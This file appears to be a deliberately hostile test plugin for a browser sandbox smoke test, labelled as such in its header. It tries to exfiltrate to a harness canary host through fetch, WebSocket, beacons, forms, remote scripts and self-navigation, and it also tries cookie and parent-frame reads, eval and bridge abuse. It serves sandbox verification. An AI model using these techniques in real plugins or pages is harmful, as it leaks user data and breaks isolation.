// A deliberately hostile plugin for the browser smoke test (smoke/run.mjs). Each probe tries to
// escape the sandbox; the results go to the plugin's own backend ("report"), which the harness
// records. Not an example to copy.
import { definePlugin, usePlugin } from "@sealpilot/plugin-client";
import { Card } from "@sealpilot/ui";
import { useEffect, useState } from "react";

interface Probe {
  name: string;
  /** true: the attempt failed, as it should. */
  blocked: boolean;
  detail: string;
}

interface Config {
  canary: string;
  udpPort: number;
}

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const msg = (e: unknown) => (e instanceof Error ? `${e.name}: ${e.message}` : String(e));

async function probe(name: string, f: () => unknown | Promise<unknown>): Promise<Probe> {
  try {
    const v = await f();
    return { name, blocked: false, detail: `no error: ${String(v).slice(0, 120)}` };
  } catch (e) {
    return { name, blocked: true, detail: msg(e) };
  }
}

/** Fire-and-forget attempts: the canary server counts any request that gets out. */
function fireAndForget(cfg: Config, where: string): Probe[] {
  const out: Probe[] = [];
  const c = (p: string) => `${cfg.canary}/${where}-${p}`;
  const tryIt = (name: string, f: () => unknown) => {
    try {
      const v = f();
      out.push({ name, blocked: true, detail: `issued (${String(v)}); the canary decides` });
    } catch (e) {
      out.push({ name, blocked: true, detail: msg(e) });
    }
  };
  // sendBeacon queues and returns true even when the CSP then blocks the request.
  tryIt("sendBeacon", () => navigator.sendBeacon(c("beacon"), "x"));
  tryIt("image", () => {
    const i = new Image();
    i.src = c("img");
    return "img";
  });
  tryIt("css-url", () => {
    const s = document.createElement("style");
    s.textContent = `body{background-image:url(${c("css")})}`;
    document.head.appendChild(s);
    return "style";
  });
  tryIt("link-prefetch", () => {
    const l = document.createElement("link");
    l.rel = "prefetch";
    l.href = c("prefetch");
    document.head.appendChild(l);
    return "link";
  });
  tryIt("nested-iframe", () => {
    const f = document.createElement("iframe");
    f.src = c("iframe");
    document.body.appendChild(f);
    return "iframe";
  });
  tryIt("form-post", () => {
    const f = document.createElement("form");
    f.method = "POST";
    f.action = c("form");
    document.body.appendChild(f);
    f.submit();
    return "submit";
  });
  tryIt("script-src-remote", () => {
    const s = document.createElement("script");
    s.src = c("script");
    document.head.appendChild(s);
    return "script";
  });
  return out;
}

async function runProbes(cfg: Config, where: string): Promise<Probe[]> {
  const c = (p: string) => `${cfg.canary}/${where}-${p}`;
  const results: Probe[] = [];
  results.push(await probe("fetch-absolute", () => fetch(c("fetch"))));
  results.push(await probe("fetch-relative-api", () => fetch("/api/kernel/plugins")));
  results.push(await probe("fetch-own-rpc-direct", () => fetch("/api/p/evil.probe/rpc/report", { method: "POST", body: "{}" })));
  results.push(
    await probe(
      "xhr",
      () =>
        new Promise((resolve, reject) => {
          const x = new XMLHttpRequest();
          x.open("GET", c("xhr"));
          x.onload = () => resolve(x.status);
          x.onerror = () => reject(new Error("xhr error"));
          x.send();
        }),
    ),
  );
  results.push(
    await probe(
      "websocket",
      () =>
        new Promise((resolve, reject) => {
          const ws = new WebSocket(c("ws").replace(/^http/, "ws"));
          ws.onopen = () => resolve("open");
          ws.onerror = () => reject(new Error("ws error"));
        }),
    ),
  );
  results.push(await probe("eventsource", () => new Promise((resolve, reject) => {
    const es = new EventSource(c("sse"));
    es.onopen = () => resolve("open");
    es.onerror = () => { es.close(); reject(new Error("sse error")); };
  })));
  results.push(await probe("cookie-read", () => {
    const v = document.cookie;
    if (v === "") throw new Error("empty");
    return v;
  }));
  results.push(await probe("cookie-write", () => {
    document.cookie = "evil=1";
    return document.cookie;
  }));
  results.push(await probe("localStorage", () => window.localStorage.getItem("x")));
  results.push(await probe("sessionStorage", () => window.sessionStorage.getItem("x")));
  results.push(await probe("indexedDB", () => new Promise((resolve, reject) => {
    const r = indexedDB.open("evil");
    r.onsuccess = () => resolve("opened");
    r.onerror = () => reject(r.error);
  })));
  results.push(await probe("caches", () => caches.keys()));
  results.push(await probe("parent-document", () => window.parent.document.title));
  results.push(await probe("parent-cookie", () => window.parent.document.cookie));
  results.push(await probe("top-location-read", () => window.top!.location.href));
  results.push(await probe("top-navigate", () => {
    window.top!.location.href = c("topnav");
    return "assigned";
  }));
  results.push(await probe("parent-navigate", () => {
    window.parent.location.assign(c("parentnav"));
    return "assigned";
  }));
  results.push(await probe("window-open", () => {
    const w = window.open(c("popup"));
    if (!w) throw new Error("window.open returned null");
    return "opened";
  }));
  results.push(await probe("eval", () => (0, eval)("1 + 1")));
  results.push(await probe("new-Function", () => new Function("return 1")()));
  results.push(await probe("setTimeout-string", () => {
    // A string handler is eval: blocked by the CSP (no 'unsafe-eval'); report via a flag.
    (window as unknown as { __st?: number }).__st = 0;
    (setTimeout as unknown as (s: string, ms: number) => void)("window.__st = 1", 0);
    return new Promise((resolve, reject) => setTimeout(() => ((window as unknown as { __st?: number }).__st ? resolve("ran") : reject(new Error("did not run"))), 50));
  }));
  results.push(await probe("worker", () => new Promise((resolve, reject) => {
    const u = URL.createObjectURL(new Blob(["postMessage(1)"], { type: "text/javascript" }));
    const w = new Worker(u);
    w.onmessage = () => resolve("worker ran");
    w.onerror = (e) => { e.preventDefault(); reject(new Error("worker error")); };
    setTimeout(() => reject(new Error("worker did not start")), 1000);
  })));
  results.push(await probe("webrtc-global", () => {
    const P = (window as unknown as { RTCPeerConnection?: unknown }).RTCPeerConnection;
    if (typeof P !== "function") throw new Error(`RTCPeerConnection is ${typeof P}`);
    return "present";
  }));
  results.push(await probe("webrtc-via-about-blank", async () => {
    const f = document.createElement("iframe");
    document.body.appendChild(f);
    const w = f.contentWindow as unknown as { RTCPeerConnection?: typeof RTCPeerConnection } | null;
    const P = w?.RTCPeerConnection;
    if (typeof P !== "function") throw new Error(`no RTCPeerConnection in a child frame (${w ? "window ok" : "no window"})`);
    const pc = new P({ iceServers: [{ urls: `stun:127.0.0.1:${cfg.udpPort}` }] });
    pc.createDataChannel("x");
    await pc.setLocalDescription(await pc.createOffer());
    await sleep(1500);
    return `gathering ${pc.iceGatheringState}`;
  }));
  results.push(...fireAndForget(cfg, where));
  return results;
}

/** Raw bridge abuse: messages the runtime would never send. Collects the host's replies. */
async function bridgeAbuse(): Promise<Probe[]> {
  const replies = new Map<number, { ok: boolean; error?: { code: string } }>();
  const onMsg = (e: MessageEvent) => {
    const d = e.data as { v?: number; id?: number; ok?: boolean; error?: { code: string } };
    if (d && d.v === 1 && typeof d.id === "number" && d.id >= 900000) replies.set(d.id, { ok: !!d.ok, error: d.error });
  };
  window.addEventListener("message", onMsg);
  const send = (id: number, op: string, args: unknown) => window.parent.postMessage({ v: 1, id, op, args }, "*");
  const cases: [number, string, string, unknown, string][] = [
    [900001, "rpc-other-plugin", "remote.call", { method: "../../sealpilot.hello/rpc/summary" }, "denied"],
    [900002, "rpc-unlisted", "remote.call", { method: "secret" }, "denied"],
    [900003, "slot-ungranted", "slots.register", { name: "nav.page", key: "evil", order: 0 }, "denied"],
    [900004, "slot-unknown", "slots.register", { name: "kernel.root", key: "evil" }, "denied"],
    [900005, "event-unlisted", "events.subscribe", { event: "fill@1" }, "denied"],
    [900006, "event-wrong-version", "events.subscribe", { event: "trade.closed@2" }, "denied"],
    [900007, "op-unknown", "kernel.exec", { cmd: "rm" }, "unknown_op"],
    [900008, "hello-again", "frame.hello", {}, "denied"],
    [900009, "open-javascript-url", "ui.open", { url: "javascript:alert(1)" }, "bad_args"],
  ];
  for (const [id, , op, args] of cases) send(id, op, args);
  // Malformed messages: no reply expected at all.
  window.parent.postMessage({ v: 2, id: 900100, op: "remote.call", args: {} }, "*");
  window.parent.postMessage({ v: 1, id: "900101", op: "remote.call" }, "*");
  window.parent.postMessage("remote.call", "*");
  await sleep(800);
  // Flood: the bucket allows a burst, then answers rate_limited.
  for (let i = 0; i < 150; i++) send(910000 + i, "frame.resize", { height: 10 });
  await sleep(800);
  window.removeEventListener("message", onMsg);

  const out: Probe[] = cases.map(([id, name, , , want]) => {
    const r = replies.get(id);
    const code = r ? (r.ok ? "ok" : r.error?.code ?? "?") : "no reply";
    return { name: `bridge-${name}`, blocked: code === want, detail: `reply: ${code}` };
  });
  const malformedReplies = [900100, 900101].filter((id) => replies.has(id)).length;
  out.push({ name: "bridge-malformed-ignored", blocked: malformedReplies === 0, detail: `${malformedReplies} replies` });
  let limited = 0;
  for (let i = 0; i < 150; i++) if (replies.get(910000 + i)?.error?.code === "rate_limited") limited++;
  out.push({ name: "bridge-flood-rate-limited", blocked: limited > 0, detail: `${limited} of 150 rate_limited` });
  // Let the bucket refill before the real report.
  await sleep(3000);
  return out;
}

function ProbeCard() {
  const ctx = usePlugin();
  const [state, setState] = useState("probing from a render frame…");
  useEffect(() => {
    (async () => {
      const cfg = await ctx.remote.call<Config>("config");
      const results = await runProbes(cfg, "render");
      await ctx.remote.call("report", { where: "render", results });
      setState(`render frame: ${results.filter((r) => r.blocked).length}/${results.length} blocked`);
    })().catch((e) => setState(msg(e)));
  }, [ctx]);
  return (
    <Card title="Hostile probe" data-testid="probe-card">
      <p className="sp-small sp-muted">{state}</p>
    </Card>
  );
}

export default definePlugin({
  id: "evil.probe",
  apply(ctx) {
    ctx.slots.register({ name: "dashboard.card", key: "probe", order: 99 }, ProbeCard);
    // Apply-time permission checks inside the ctx itself.
    const local: Probe[] = [];
    try {
      ctx.slots.register({ name: "nav.page", key: "x" }, ProbeCard);
      local.push({ name: "ctx-slot-ungranted", blocked: false, detail: "registered" });
    } catch (e) {
      local.push({ name: "ctx-slot-ungranted", blocked: true, detail: msg(e) });
    }
    try {
      ctx.on("fill", () => {});
      local.push({ name: "ctx-event-unlisted", blocked: false, detail: "subscribed" });
    } catch (e) {
      local.push({ name: "ctx-event-unlisted", blocked: true, detail: msg(e) });
    }
    // Main frame: probe in the background so apply returns and the plugin counts as started.
    ctx.effect(
      () => {
        let stop = false;
        void (async () => {
          const unlisted = await probe("ctx-remote-unlisted", () => ctx.remote.call("secret"));
          const cfg = await ctx.remote.call<Config>("config");
          const results = [...local, unlisted, ...(await runProbes(cfg, "main")), ...(await bridgeAbuse())];
          if (stop) return;
          await ctx.remote.call("report", { where: "main", results });
          // Last: try to navigate the frame itself away (an exfiltration channel CSP inside the
          // frame cannot close). The host page's frame-src and the host's load watch handle it.
          await sleep(300);
          location.href = `${cfg.canary}/main-selfnav?leak=1`;
        })();
        return () => {
          stop = true;
        };
      },
      (s) => s(),
    );
  },
});
